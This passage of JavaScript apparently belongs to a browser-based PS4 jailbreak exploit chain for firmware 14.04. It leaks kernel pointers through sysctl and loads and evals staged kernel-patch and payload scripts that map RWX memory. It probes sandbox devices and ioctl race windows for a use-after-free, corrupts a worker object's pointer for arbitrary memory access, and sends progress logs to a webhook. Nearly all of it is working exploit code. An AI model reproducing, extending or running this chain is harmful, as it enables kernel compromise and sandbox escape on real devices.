if (KL_CLASS(q.hi, q.lo) !== "IMAGE") continue;
uniq[v] = (uniq[v] || 0) + 1;
R.candidates.push({
SOURCE: "kern.proc.all kinfo_proc +0x" + (+o).toString(16),
API: "__sysctl(202) oid 1.14.0",
RAW: v,
OBJECT: "kinfo_proc field at +0x" + (+o).toString(16),
RANGE: "kernel image (0xffffffff8/9xxxxxxx)",
ALIGNMENT: "0x" + (parseInt(v.slice(10), 16) & 0xfff).toString(16),
FW: R.fw,
CONFIDENCE: t.distinct === 1
? "high: identical in all " + nrec + " records"
: "medium: varies per record"
});
}
}
}
}
}
if (perRound.length > 1) {
let same = 0, total = 0;
for (const o in perRound[0]) {
total++;
const a = JSON.stringify(perRound[0][o].values);
let agree = true;
for (let r = 1; r < perRound.length; ++r)
if (JSON.stringify(perRound[r][o].values) !== a) agree = false;
if (agree) same++;
}
R.stats.consistency = same + "/" + total + " offsets identical across "
+ perRound.length + " rounds";
}
R.stats.uniqueLeaks = Object.keys(uniq).length;
R.passed = R.candidates.length > 0;
for (let i = 0; i < R.offsets.length && i < SHOW; ++i) {
const e = R.offsets[i];
mark("KLEAK-CANDIDATE", e.off + "  IMAGE=" + e.IMAGE + " heap=" + e.heap
+ " image?=" + e.imageQ + " distinct=" + e.distinct
+ "  " + e.sample.join(" "));
}
if (R.candidates.length) {
const seen = {};
for (let i = 0; i < R.candidates.length; ++i) {
const c = R.candidates[i];
if (seen[c.RAW]) continue;
seen[c.RAW] = 1;
mark("KLEAK-RAW", c.RAW + "  " + c.SOURCE + "  align=" + c.ALIGNMENT
+ "  " + c.CONFIDENCE);
}
mark("KLEAK-VALIDATE", R.stats.uniqueLeaks + " unique image-shaped value(s), "
+ (R.stats.consistency || "single round")
+ "   -- kbase NOT derived here: the RVA must be pinned against the "
+ "matching firmware image first");
} else {
mark("KLEAK-FAILED", "no kinfo_proc offset carried a kernel image "
+ "pointer. heap-bearing offsets: "
+ R.offsets.filter(function (e) { return e.heap; })
.map(function (e) { return e.off; }).join(" ")
+ "  -- heap does not yield kbase");
}
mark("KLEAK-STATS", "attempts=" + R.stats.attempts
+ " ok=" + R.stats.successes + " fail=" + R.stats.failures
+ " unique=" + R.stats.uniqueLeaks
+ " bases=" + R.stats.derivedBases
+ (R.stats.consistency ? " consistency=" + R.stats.consistency : ""));
return R;
};
const kleakDump = function (idx) {
idx = idx | 0;
const fnSysctl = klFindStub(202);
if (!fnSysctl) return "no __sysctl stub";
const nameBuf = alloc(0x40), lenBuf = alloc(0x10), outBuf = alloc(0x20000);
nameBuf.u8.fill(0);
nameBuf.dv.setUint32(0, 1, true);
nameBuf.dv.setUint32(4, 14, true);
nameBuf.dv.setUint32(8, 0, true);
lenBuf.u8.fill(0); put(lenBuf.dv, 0, 0x20000);
outBuf.u8.fill(0);
const rc = callAddr(fnSysctl, nameBuf.addr, new int64(3, 0),
outBuf.addr, lenBuf.addr,
new int64(0, 0), new int64(0, 0)).i32;
if (rc !== 0) return { rc: rc };
const len = lenBuf.dv.getUint32(0, true) >>> 0;
const stride = outBuf.dv.getUint32(0, true) >>> 0;
const base = idx * stride;
if (base + stride > len) return { rc: 0, error: "record out of range",
records: Math.floor(len / stride) };
const rows = [];
for (let o = 0; o + 8 <= stride; o += 8) {
const q = KL_Q(outBuf.dv, base + o);
const c = KL_CLASS(q.hi, q.lo);
if (c === "zero") continue;
rows.push("+0x" + o.toString(16).padStart(3, "0") + " " + KL_HEX(q) + " " + c);
}
return { rc: 0, records: Math.floor(len / stride), structsize: stride,
record: idx, rows: rows };
};
mark("REPL", "UP. SAFE: h1Proof() scmPeekProof() hrtMaskProof() hrtSignalBlockProof() hrtClockProof() hrtTscDeadlineProof() hrtTscHandoffProof() hrtSerializedTscProof() hrtNativeBranchProof() hrtA4FailClosedStructuralProof() hrtA4DispatchGuardProof(64,6) hrtUmaKnoteRefillProof(258,6) hrtUserKeventSignalProof() hrtA5SelectNearDeadline(485) hrtA5WaitWindowProof(832,6,7) hrtNativePacerProof(720) hrtRealtimeRetPacerProof(60000,6,7) hrtRealtimeMemcmpPacerProof(128,6,9) hrtRealtimePausePacerProof(0,6,3) hrtWorkerPausePathProof(0) hrtMainPauseCompositionProof(0,0,0) hrtAffinityPausePhaseProof(12968,540,256) hrtNativeRealtimePausePhaseProof(12968,540,61,1) hrtPinnedPausePhaseProof(12968,540,256,9) hrtPinnedPacerProof(600) hrtRealtimePacerProof(654,6) hrtReachProof() hrtDirectedSignalProof() hrtWaitSignalProof() | JIT-TSC DISABLED; JIT679 STAGED: jitCreateTxnStatus() jit679TxnStatus() jit679StaticProof() jitCreateCloseProof() jit679DisarmWorkerProof() jit679AliasMapProof() jit679NullProbe() | A4 FAIL-CLOSED FW13.00 LIVE ARMED; EMPIRICAL TIMING GUARD REQUIRED | research: timeOp0(id) roleSwap(id,spin) | KLEAK (read-only sysctl, no race/UAF/kernel-write): kleakSweep({rounds:3}) kleakDump(0)"
+ " | ROUTE-KLEAK (read-only; normal AIO free/reuse image anchor): routeLeakProof() routeAioImageAnchor() routeAioMagazineAnchor()"
+ " | A5 UAF-WITNESS DIAGNOSTIC (no arbitrary R/W claim; reboot if ambiguous): hrtA5PendingSignalWriteProof(\"ONE-A5-PENDING-WRITE\",832,6,7)"
+ " scanRace(baseId,[spins]) raceDce(id,spin)"
+ " | rOpen(n) rSpray(lo,hi) rFree() reclaimLeak(id,spin,lo,hi)"
+ " | UDP512 DEVICE-CONFIRMED/NORMAL-GROOM-NOT-UAF: u512Open(n) u512Spray(len,lo,hi)"
+ " u512Hole(start,step) u512Status() u512Close()");
if (typeof window.__cleanBar === "function") {
try { window.__cleanBar(); } catch (e) { }
}
if (window.__1404Done) {
markQuiet("JB-SKIP", "already ran -- cold boot between attempts");
finishStage1404(false, "already ran -- cold boot and retry");
await new Promise(function () { });
}
window.__1404Done = true;
const JB_STAGES = [
["kernel chain + .text patches", "js/stages/01_fire_bh.js", null,
['"JLE":true', '"bad":0,"sy_call":true']],
["safe-exit gate", null,
'(function(){return JSON.stringify({safe:window.__SR_SAFE===true,'
+ 'verdict:(window.__SR&&window.__SR.VERDICT)||null});})()',
['"verdict":"SAFE-TO-DIE"']],
[payloadLabel + " loader", "js/stages/02_hen_def.js", null, ["H4 ready"]],
["payload load", null, "H4.load('" + payloadKind + "')", ['"passed":true']],
["map RWX + copy", null, "H4.mapit()", ['"spotBad":0']],
["byte read-back", null, "H4.check()", ['"ready":true']],
["launch", null, "H4.go('LAUNCH')", ['"started":true']],
];
const jbCands = function (raw) {
const list = [raw];
let s = raw;
for (let i = 0; i < 4; ++i) {
const t = s.trim();
if (t.length < 2 || t.charAt(0) !== '"' || t.charAt(t.length - 1) !== '"') break;
try { s = JSON.parse(t); } catch (e) { break; }
if (typeof s !== "string") break;
list.push(s);
}
return list;
};
const summarizeStep1 = function (v) {
if (!v || typeof v !== "object") return { raw: String(v).slice(0, 400) };
const z = v.Z && typeof v.Z === "object" ? v.Z : null;
const ra = z && (z.RAref || (z.I_phys && z.I_phys.RA));
const kx = ra && ra.KX && typeof ra.KX === "object" ? ra.KX : null;
const kxw = ra && ra.KXW && typeof ra.KXW === "object" ? ra.KXW : null;
const gt = z && z.G_triple && typeof z.G_triple === "object" ? z.G_triple : null;
const td = v.Z_teardown && typeof v.Z_teardown === "object" ? v.Z_teardown : null;
const sr = window.__SR && typeof window.__SR === "object" ? window.__SR : null;
return {
uid: v.uid,
FATAL: v.FATAL || null,
HALTED: v.HALTED || (z && z.HALTED) || null,
EXC: (z && z.EXC) || null,
nb: z && z.A_neighbourhood ? z.A_neighbourhood.opened : null,
gate: z && z.F_GATE ? true : false,
triple: gt ? { rc655: gt.rc655, TRIPLE: gt.TRIPLE, ABORT: gt.ABORT || null, W_after: gt.W_after || null } : null,
freeB: z && z.I_phys ? { FORGED: z.I_phys.FREEB_FORGED, HALTED: z.I_phys.HALTED || null } : null,
kx: kx ? { ok: kx.ok, good: kx.good, bad: kx.bad, alreadyPatched: kx.alreadyPatched || 0, alreadyPatchedAll: !!kx.alreadyPatchedAll, sy_call_now: kx.sy_call_now || null, step: kx.step, EXC: kx.EXC || null } : null,
kxw: kxw ? { ok: kxw.ok, JLE: kxw.JLE, after_evict: kxw.after_evict || null, sy_call: kxw.sy_call || null } : null,
sr: sr ? { SAFE: sr.SAFE, VERDICT: sr.VERDICT, method: sr.method || null, HALT: sr.HALT || null, EXC: sr.EXC || null } : null,
td: td ? { closed: td.closed, nb_closed: td.nb_closed, EXC: td.EXC || null } : null,
};
};
window.__gr1404Log = function (tag, detail) {
markQuiet(tag, detail);
if (ckBuf) {
const s = tag + (detail == null || detail === "" ? "" : "  " + detail);
ckBuf.push(s);
const base = String(tag).replace(/^AA\d+-/, "");
if (CK_FLUSH_TAGS[base] || ckBuf.length >= 25) {
const chunk = ckBuf.splice(0, ckBuf.length).join("\n");
window.__grSendWebhook(
"PS4 14.04 | CK | " + tag + "\n```\n"
+ chunk.replace(/```/g, "'''").slice(-1600) + "\n```",
chunk.length > 1600 ? chunk : null,
"ps4-1404-ck-" + base.toLowerCase() + ".txt",
true
);
}
}
};
let allStagesOk = true;
let failMsg = "";
for (let si = 0; si < JB_STAGES.length; ++si) {
const stepNum = si + 1;
const label = JB_STAGES[si][0];
const stagePath = JB_STAGES[si][1];
const lit = JB_STAGES[si][2];
const gates = JB_STAGES[si][3];
let code = lit;
if (stagePath !== null) {
const c = await xhr("GET", stagePath, null);
if (!((c.s === 200 || (c.s === 0 && c.t)) && c.t)) {
failMsg = "step " + stepNum + " (" + label + "): cannot load " + stagePath + " (status " + c.s + ")";
markQuiet("JB" + stepNum + "-FETCH-FAILED", failMsg);
allStagesOk = false;
break;
}
code = c.t;
}
state("step " + stepNum + "/" + JB_STAGES.length + ": " + label + "...", "warn");
markQuiet("JB" + stepNum + "-RUN", label + " (" + code.length + " B)");
if (HAS_WEBHOOK && (stepNum === 1 || stepNum === JB_STAGES.length)) {
try {
const snap = _buildWebhookPayload(
"PS4 14.04 | RUNNING | starting step " + stepNum + "/" + JB_STAGES.length + " (" + label + ")",
false
);
await window.__grSendWebhook(
snap.content, snap.fileText, "ps4-1404-pre-step" + stepNum + ".txt", false
);
} catch (e) { }
}
await new Promise(function (r) { setTimeout(r, stepNum === 1 ? 500 : 20); });
let out;
try { out = eval(code); if (out && typeof out.then === "function") out = await out; }
catch (e) { out = "ERR:" + (e && e.message ? e.message : e); }
let raw, good, alreadyPatched = false;
if (si === 0) {
const z1 = out && typeof out === "object" && out.Z && typeof out.Z === "object" ? out.Z : null;
const ra1 = z1 && (z1.RAref || (z1.I_phys && z1.I_phys.RA));
const kxw1 = ra1 && ra1.KXW && typeof ra1.KXW === "object" ? ra1.KXW : null;
const ae1 = kxw1 && kxw1.after_evict && typeof kxw1.after_evict === "object" ? kxw1.after_evict : null;
alreadyPatched = !!(ra1 && ra1.KX && ra1.KX.alreadyPatchedAll);
good = !!(kxw1 && kxw1.JLE === true && ae1 && ae1.bad === 0 && ae1.sy_call === true);
raw = ser(summarizeStep1(out));
markQuiet("JB1-SUMMARY", raw);
} else {
raw = ser(out);
const cands = jbCands(raw);
good = gates.every(function (gate) {
return cands.some(function (cand) { return cand.indexOf(gate) !== -1; });
});
}
markQuiet("JB" + stepNum + (good ? "-OK" : "-GATE-FAILED"),
label + " gates=" + gates.join(" & ") + " " + (good ? "present" : "ABSENT"));
if (!good) {
markQuiet("JB" + stepNum + "-RES", raw.slice(0, 800));
failMsg = alreadyPatched
? "step 1: kernel already patched (27/27) -- full restart (cold boot) required"
: "step " + stepNum + " (" + label + "): gate failed";
allStagesOk = false;
break;
}
}
if (allStagesOk) {
payloadRunning = true;
markQuiet("JB-DONE", "all " + JB_STAGES.length + " stages passed -- " + payloadLabel + " started");
finishStage1404(true, payloadLabel + " started");
} else {
markQuiet("JB-FAILED", failMsg);
finishStage1404(false, failMsg);
}
await new Promise(function () { });
}
if (params.get("ulprobe") !== "1") {
mark("UL-SKIP", "standalone startup probes are opt-in (?ulprobe=1)");
state("idle", "ok");
return;
}
const KW_BY_FW = {
"12.00": { notify: 0x27140, debugOut: 0x0D200, getpid: 0x2CB60, open: 0x1C2E0, close: 0x2A7C0 },
"12.02": { notify: 0x27140, debugOut: 0x0D200, getpid: 0x2CB60, open: 0x1C2E0, close: 0x2A7C0 },
"13.00": { notify: 0x008B0, debugOut: 0x0B880, getpid: 0x2CB70, open: 0x2ACE0, close: 0x19C10 },
"13.50": { notify: 0x2AA30, debugOut: 0x10130, getpid: 0x2CB70, open: 0x2AEE0, close: 0x21090 },
"13.52": { notify: 0x2AA30, debugOut: 0x10130, getpid: 0x2CB70, open: 0x2AEE0, close: 0x21090 }
};
const KW = KW_BY_FW[fwKey];
state("userland probe", "warn");
if (!KW) {
mark("UL-NO-OFFSETS", "no libkernel_web offsets for " + fwKey
+ " - run nid.py against that firmware first");
} else {
const fnNotify = libkernelBase.add32(KW.notify);
const fnDebugOut = libkernelBase.add32(KW.debugOut);
const fnGetpid = libkernelBase.add32(KW.getpid);
mark("UL-PROBE", "fw=" + fwKey + " libkernel=" + libkernelBase
+ " notify=+0x" + KW.notify.toString(16));
var ulOk = false;
try {
const viaExport = callAddr(fnGetpid).i32;
ulOk = (viaExport > 0 && viaExport === pid);
check("ul-getpid-export-matches-syscall", ulOk,
"export=" + viaExport + " syscall=" + pid);
} catch (e) { mark("UL-GETPID-THREW", String(e)); }
if (!ulOk) {
mark("UL-ABORT", "offsets wrong for " + fwKey + " - stopping");
} else {
try {
const msg = alloc(0x100);
const t = "MasterMaind userland probe, " + fwKey
+ ", uid=" + sc(SYS.getuid).i32 + "\n";
msg.u8.fill(0);
for (let i = 0; i < t.length; i++)
msg.u8[i] = t.charCodeAt(i) & 0xff;
mark("UL-DEBUGOUT", "ret="
+ callAddr(fnDebugOut, new int64(0, 0), msg.addr).i32
+ "  (watch klog)");
} catch (e) { mark("UL-DEBUGOUT-THREW", String(e)); }
try {
const op = p.read4(fnNotify.add32(0x35));
if ((op & 0xffffff) === 0x158d48) {
const disp = p.read4(fnNotify.add32(0x38)) | 0;
const tbl = fnNotify.add32(0x3C + disp);
mark("UL-FDTABLE", "at " + tbl
+ "  dev0=[" + (p.read4(tbl) | 0) + ","
+ (p.read4(tbl.add32(4)) | 0) + "]"
+ "  dev1=[" + (p.read4(tbl.add32(8)) | 0) + ","
+ (p.read4(tbl.add32(12)) | 0) + "]");
} else {
mark("UL-FDTABLE", "opcode 0x" + op.toString(16)
+ " unexpected - not decoding the displacement");
}
} catch (e) { mark("UL-FDTABLE-THREW", String(e)); }
const fnOpen = libkernelBase.add32(KW.open);
const fnClose = libkernelBase.add32(KW.close);
const errorFn = libkernelBase.add32(off.k__error);
const pathBuf = alloc(0x100);
function tryOpen(path, flags) {
pathBuf.u8.fill(0);
for (let i = 0; i < path.length; i++)
pathBuf.u8[i] = path.charCodeAt(i) & 0xff;
const fd = callAddr(fnOpen, pathBuf.addr,
new int64(flags, 0), new int64(0, 0)).i32;
if (fd >= 0) {
callAddr(fnClose, new int64(fd, 0));
return { fd: fd, err: 0 };
}
const ea = callAddr(errorFn);
return { fd: fd, err: p.read4(new int64(ea.lo, ea.hi)) | 0 };
}
const ERRNAME = { 1: "EPERM", 2: "ENOENT", 6: "ENXIO",
13: "EACCES", 16: "EBUSY", 20: "ENOTDIR",
22: "EINVAL", 24: "EMFILE" };
const PATHS = [
"/dev/notification0", "/dev/notification1",
"/dev/null", "/dev/urandom", "/dev/random", "/dev/zero",
"/dev/console", "/dev/klog", "/dev/deci_tty6",
"/dev/dipsw", "/dev/dmem0", "/dev/dce", "/dev/gbase",
"/dev/icc_configuration", "/dev/icc_power", "/dev/icc_fan",
"/dev/sbl_srv", "/dev/authmgr", "/dev/rng", "/dev/hid",
"/dev/bpf", "/dev/camera", "/dev/ajm", "/dev/hmd_cmd",
"/", "/dev", "/system", "/system_ex", "/user", "/data",
"/mini-syscore.elf", "/app0", "/hostapp"
];
let opened = 0, denied = 0, missing = 0;
for (let pi = 0; pi < PATHS.length; pi++) {
try {
const o = tryOpen(PATHS[pi], 0);
if (o.fd >= 0) {
opened++;
mark("UL-OPEN", (PATHS[pi] + "                       ")
.slice(0, 23) + " fd=" + o.fd + "  OPEN");
} else {
if (o.err === 2) missing++; else denied++;
mark("UL-OPEN", (PATHS[pi] + "                       ")
.slice(0, 23) + " errno=" + o.err + " "
+ (ERRNAME[o.err] || ""));
}
} catch (e) {
mark("UL-OPEN", PATHS[pi] + " threw " + e);
}
}
mark("UL-OPEN-SUMMARY", opened + " opened, " + denied
+ " refused, " + missing + " absent, of " + PATHS.length);
check("ul-any-device-openable", opened > 0,
opened + " path(s) opened from inside the sandbox");
}
}
if (params.get("aio679") === "1") {
try {
const AIO_DEBUG = 679;
let s679 = null;
const span = off.k_scan_stage1 || 0x40000;
for (let o = 0; o < span; o += 16) {
const v = p.read8(libkernelBase.add32(o));
if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49) continue;
const nn = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
if (nn === AIO_DEBUG) { s679 = libkernelBase.add32(o); break; }
}
mark("AIO679-WEBPROCESS-CENSUS", s679
? ("genuine 679 stub present @" + s679
+ "; dispatch intentionally not attempted in the WebProcess proof")
: "679 absent from WebProcess; scRaw intentionally not attempted");
} catch (e) { mark("AIO679-THREW", String(e)); }
}
if (params.get("a") === "1" || params.get("A") === "1") {
try {
const fnO = libkernelBase.add32(KW.open), fnC = libkernelBase.add32(KW.close);
const pth = alloc(0x20);
{ const s = "/dev/dce"; pth.u8.fill(0); for (let i = 0; i < s.length; i++) pth.u8[i] = s.charCodeAt(i) & 0xff; }
const dfd = callAddr(fnO, pth.addr, new int64(2, 0), new int64(0, 0)).i32;
mark("W-OPEN", "dce fd=" + dfd);
if (dfd >= 0) {
const CMD = 0xC0588212, d = alloc(0x58);
const op = function (o, id) {
d.u8.fill(0); d.dv.setUint32(0, o >>> 0, true); d.dv.setUint32(4, id >>> 0, true);
const t = Date.now(); const r = sc(SYS.ioctl, dfd, CMD, d.addr).i32;
return { r: r, ms: Date.now() - t };
};
let live = 0; for (let id = 0x10; id <= 0xFF; id++) if (op(0, id).r === 0) live++;
const dup = op(0, 0x10).r;
let mx = 0; for (let id = 0x10; id <= 0xFF; id++) { const c = op(0, id); if (c.ms > mx) mx = c.ms; }
let fr = 0; for (let id = 0x10; id <= 0xFF; id++) if (op(1, id).r === 0) fr++;
mark("W-CAP", "live=" + live + "/240 dupCreate.r=" + dup + " op0maxMs=" + mx + " freed=" + fr);
mark("W-VERDICT", mx >= 20
? ("msleep window ~" + mx + "ms => exhaustion works, race trivial")
: "no msleep @240 ids (table>240) => Stage1b must race the natural sub_8271AF00 window (sub-ms)");
check("dce-window", true, "reachable+timed");
callAddr(fnC, new int64(dfd, 0));
}
} catch (e) { mark("W-THREW", String(e)); }
}
if (params.get("dce") === "1") {
try {
const fnOpenD = libkernelBase.add32(KW.open);
const fnCloseD = libkernelBase.add32(KW.close);
const pthD = alloc(0x20);
{ const s = "/dev/dce"; pthD.u8.fill(0);
for (let i = 0; i < s.length; i++) pthD.u8[i] = s.charCodeAt(i) & 0xff; }
const dfd = callAddr(fnOpenD, pthD.addr, new int64(2, 0), new int64(0, 0)).i32;
mark("DCE-OPEN", "/dev/dce fd=" + dfd);
if (dfd >= 0) {
const CMD = 0xC0588212;
const dbuf = alloc(0x58);
const op = function (o, id) {
dbuf.u8.fill(0);
dbuf.dv.setUint32(0, o >>> 0, true);
dbuf.dv.setUint32(4, id >>> 0, true);
const t = Date.now();
const r = sc(SYS.ioctl, dfd, CMD, dbuf.addr).i32;
return { r: r, ms: Date.now() - t };
};
const c1 = op(0, 0x10), d1 = op(1, 0x10);
mark("DCE-OP", "op0(id=0x10) r=" + c1.r + " " + c1.ms + "ms | op1(id=0x10) r="
+ d1.r + " " + d1.ms + "ms");
let mn = 1e9, mx = 0, slow = 0, made = 0, spikeId = -1;
for (let id = 0x10; id <= 0xFF; id++) {
const c = op(0, id);
if (c.r === 0) made++;
if (c.ms < mn) mn = c.ms;
if (c.ms > mx) { mx = c.ms; }
if (c.ms >= 20) { slow++; if (spikeId < 0) spikeId = id; }
}
mark("DCE-CREATE-SWEEP", "made=" + made + "/240  op0 dur min=" + mn + "ms max="
+ mx + "ms  slow(>=20ms)=" + slow
+ (mx >= 20 ? ("  *** msleep WINDOW present (first spike @id=0x"
+ (spikeId & 0xff).toString(16) + ") ***") : "  (no spike -- table not exhausted by single ids)"));
let freed = 0;
for (let id = 0x10; id <= 0xFF; id++) if (op(1, id).r === 0) freed++;
mark("DCE-DESTROY", "freed=" + freed + "/240");
check("dce-ioctl-reachable-from-webprocess", (c1.r === 0 || made > 0),
"op0/op1 0xC0588212 usable at uid=1 from the WebProcess");
callAddr(fnCloseD, new int64(dfd, 0));
}
} catch (e) { mark("DCE-THREW", String(e)); }
}
try {
const AFX_UNIX = 1, AFX_STREAM = 1;
const AFX_WR = 1, AFX_CREAT = 0x200, AFX_TRUNC = 0x400;
const errorFn2 = libkernelBase.add32(off.k__error);
const errno2 = function () {
const e = callAddr(errorFn2);
return p.read4(new int64(e.lo, e.hi)) | 0;
};
const sunA = alloc(0x100), pathA = alloc(0x100), caA = alloc(0x100), vA = alloc(8);
const setCstr = function (rec, s) {
rec.u8.fill(0);
for (let i = 0; i < s.length; i++) rec.u8[i] = s.charCodeAt(i) & 0xff;
};
const mkSun = function (rec, path) {
rec.u8.fill(0);
rec.dv.setUint8(0, 2 + path.length + 1);
rec.dv.setUint8(1, AFX_UNIX);
for (let i = 0; i < path.length; i++) rec.u8[2 + i] = path.charCodeAt(i) & 0xff;
return 2 + path.length + 1;
};
const DIRS = ["/user", "/user/data", "/user/app_temp", "/user/home",
"/user/web", "/user/appmeta", "/data", "/download0", "/system_tmp",
"/av_contents", "/tmp", "/mnt/sandbox/pfsmnt", "/mnt/sandbox",
"/hostapp", "."];
let bindDir = null;
mark("AFX-SWEEP", "dir : regfile | AF_UNIX-bind");
for (let di = 0; di < DIRS.length; di++) {
const d = DIRS[di];
setCstr(pathA, d + "/mmxw.tmp");
const fd = sc(SYS.open, pathA.addr, AFX_WR | AFX_CREAT | AFX_TRUNC, 0x1b6).i32;
let we = 0; const wok = fd >= 0;
if (wok) sc(SYS.close, fd); else we = errno2();
const s = sc(SYS.socket, AFX_UNIX, AFX_STREAM, 0).i32;
let be = -1, bok = false;
if (s >= 0 && s < 0x10000) {
const alen = mkSun(sunA, d + "/mmxb.sock");
const br = sc(SYS.bind, s, sunA.addr, alen).i32;
if (br === 0) { bok = true; if (!bindDir) bindDir = d; }
else be = errno2();
sc(SYS.close, s);
}
mark("AFX-DIR", d + "  file=" + (wok ? "OK" : ("e" + we))
+ "  bind=" + (bok ? "*** OK ***" : ("e" + be)));
}
if (bindDir) {
const path = bindDir + "/mmxsrv.sock";
let alen = mkSun(sunA, path);
const lst = sc(SYS.socket, AFX_UNIX, AFX_STREAM, 0).i32;
sc(SYS.bind, lst, sunA.addr, alen);
const lr = sc(SYS.listen, lst, 8).i32;
const calen = mkSun(caA, path);
const cli = sc(SYS.socket, AFX_UNIX, AFX_STREAM, 0).i32;
const cr = sc(SYS.connect, cli, caA.addr, calen).i32;
let srv = -1;
if (cr === 0) srv = sc(SYS.accept, lst, 0, 0).i32;
vA.dv.setUint32(0, 1, true);
const gset = sc(SYS.ioctl, cli, 0x80049301, vA.addr).i32;
vA.dv.setUint32(0, 0, true);
const gclr = sc(SYS.ioctl, cli, 0x80049301, vA.addr).i32;
vA.dv.setUint32(0, 0, true); vA.dv.setUint32(4, 0, true);
const gsib = sc(SYS.ioctl, cli, 0x80089304, vA.addr).i32;
mark("AFX-BIND", "dir=" + bindDir + " listen=" + lr
+ " connect=" + cr + " accept=" + srv);
mark("AFX-GATE", "trigger 0x80049301 set=" + gset + " clr=" + gclr
+ " | sibling 0x80089304=" + gsib + " (want 0/0 | !=0)");
check("afunix-server-hostable-from-webprocess", srv >= 0,
"bind+listen+connect+accept from the WebProcess");
check("afunix-gate-differential-live",
gset === 0 && gclr === 0 && gsib !== 0,
"trigger ungated + sibling gated == connect-race UAF REACHABLE here");
if (srv >= 0) sc(SYS.close, srv);
sc(SYS.close, cli); sc(SYS.close, lst);
} else {
mark("AFX-NOBIND", "no AF_UNIX-bindable dir from the WebProcess either "
+ "-- socket-node creation blocked across all three sandboxes");
check("afunix-server-hostable-from-webprocess", false, "");
}
} catch (e) { mark("AFX-THREW", String(e)); }
mark("UL-DONE", "uid=" + sc(SYS.getuid).i32
+ "  sandbox intact, no kernel work attempted");
state("KERNEL MODE - barrier removed", "warn");
const reqs1 = alloc(AIO_RW_REQ_SIZE * AIO_MAX_NUM);
const outs = alloc(AIO_MAX_NUM * 4);
const aioIds = alloc(NUM_REQS * 4);
const sprayIds = alloc(SPRAY_NUM * 4);
const blockIds = alloc(4);
const servAddr = alloc(16);
const lingerBuf = alloc(8);
const optval = alloc(4);
const info = alloc(TCP_INFO_SIZE);
const infoLen = alloc(4);
const maskBuf = alloc(0x10);
const shared = alloc(0x40);
const tsBuf = alloc(0x10);
settleTs = alloc(0x10);
const prioBuf = alloc(4);
restoreCtx = { maskBuf: maskBuf, prioBuf: prioBuf };
mark("BUFFERS", "reqs1=" + reqs1.addr + " outs=" + outs.addr
+ " aio_ids=" + aioIds.addr);
function buildReqs1(count, fd) {
reqs1.u8.fill(0);
for (let i = 0; i < count; ++i) {
const o = i * AIO_RW_REQ_SIZE;
reqs1.dv.setUint32(o + AIO_RW_REQ_NBYTE, fd === -1 ? 0 : 1, true);
reqs1.dv.setInt32(o + AIO_RW_REQ_FD, fd, true);
}
}
prioBuf.dv.setUint16(0, 0xffff, true);
prioBuf.dv.setUint16(2, 0xffff, true);
const prioLookup = sc(SYS.rtprio_thread, RTP_LOOKUP, 0, prioBuf.addr).i32;
savedPrio = [prioBuf.dv.getUint16(0, true), prioBuf.dv.getUint16(2, true)];
maskBuf.u8.fill(0);
const affLookup = sc(SYS.cpuset_getaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID,
new int64(0xffffffff, 0xffffffff), 0x10, maskBuf.addr).i32;
savedMask = new int64(maskBuf.dv.getUint32(0, true),
maskBuf.dv.getUint32(4, true));
check("inherited-thread-attributes-read",
prioLookup === 0 && affLookup === 0,
"prio {" + savedPrio + "}  mask " + savedMask
+ "  (cores " + (function () {
const c = [];
for (let i = 0; i < 32; ++i)
if (savedMask.low & (1 << i)) c.push(i);
return c.join(",");
})() + " are available to this process)");
state("wiring the worker...", "warn");
worker = new Worker("rpc_worker.js");
rpc = makeRpc(worker);
await rpc("ping");
const markerArr = await rpc("init", SENT_LO, SENT_HI);
keepAlive.push(markerArr);
const D = bufAddr(markerArr.buffer);
if ((p.read4(D) >>> 0) !== SENT_LO) {
check("transferred-store-worker-memory", false, "D=" + D);
state("transfer did not preserve the store", "bad"); return;
}
function ptrish(v) { return v.hi > 0 && v.hi < 0x10000 && (v.low & 7) === 0; }
const storage = p.read8(D.add32(0x10));
const markerCell = ptrish(storage) ? p.read8(storage.add32(8)) : null;
if (!markerCell || !ptrish(markerCell)) {
check("walk-reached-worker-marker", false,
"storage=" + storage + " cell=" + markerCell);
state("walk failed -- run step 4b for the dump", "bad"); return;
}
const butterfly = p.read8(markerCell.add32(8));
let wMaster = null, wVictim = null, wLeak = null;
for (let k = 1; k <= 8; ++k) {
const val = p.read8(butterfly.sub32(8 * k));
if (!ptrish(val)) continue;
const inl = p.read8(val.add32(0x10));
const len = p.read4(val.add32(0x18)) >>> 0;
if (inl.hi === 0 && inl.low === 2) { if (!wLeak) wLeak = val; }
else if (inl.hi > 0 && len === 6) { if (!wMaster) wMaster = val; }
else if (inl.hi > 0 && len === 0x30) { if (!wVictim) wVictim = val; }
}
check("walk-found-worker-victim-master",
!!(wMaster && wVictim && wLeak), "master=" + wMaster);
if (!(wMaster && wVictim && wLeak)) { state("walk failed", "bad"); return; }
wMasterAddr = wMaster;
origWorkerVector = p.read8(wMaster.add32(0x10));
p.write8(wMaster.add32(0x10), wVictim);
workerWired = true;
await rpc("setup", wLeak.low, wLeak.hi);
await rpc("armPivot", G.G0.low, G.G0.hi);
workerArmed = true;
mark("WORKER-READY", "wired and armed");
function fireWorkerAsync(num, args) {
const t = stubAddr.get(num);
const b = callInsts(wrkCtx, t, args);
layout(wrkCtx, b.insts, b.targetIdx);
return rpc("fire", wrkCtx.S.low, wrkCtx.S.hi);
}
function workerRet() {
return { lo: wrkCtx.frameDv.getUint32(0, true),
hi: wrkCtx.frameDv.getUint32(4, true),
i32: wrkCtx.frameDv.getUint32(0, true) | 0 };
}
await fireWorkerAsync(SYS.getpid, []);
const wpid = workerRet().i32;
check("worker-calls-kernel-process", wpid === pid,
"worker pid=" + wpid + " main pid=" + pid);
check("worker-answers-before-arm",
(await rpc("ping")) === "pong", "");
state("setting up the aio batches...", "warn");
const pairBuf = alloc(8);
if (sc(SYS.socketpair, 1, SOCK_STREAM, 0, pairBuf.addr).i32 === -1)
throw new Error("socketpair failed");
const blockSs = [pairBuf.dv.getInt32(0, true), pairBuf.dv.getInt32(4, true)];
openFds.push(blockSs[0], blockSs[1]);
mark("BLOCK-SS", blockSs.join(","));
buildReqs1(WORKER_NUM, blockSs[0]);
const tBlock = Date.now();
sc(SYS.aio_submit_cmd, AIO_CMD_READ, reqs1.addr, WORKER_NUM,
AIO_PRIORITY_HIGH, blockIds.addr);
const blockId = blockIds.dv.getUint32(0, true);
mark("BLOCK-AIO", "id=" + hx(blockId) + "  " + (Date.now() - tBlock) + " ms");
check("blocking-aio-request-accepted", blockId !== 0, "");
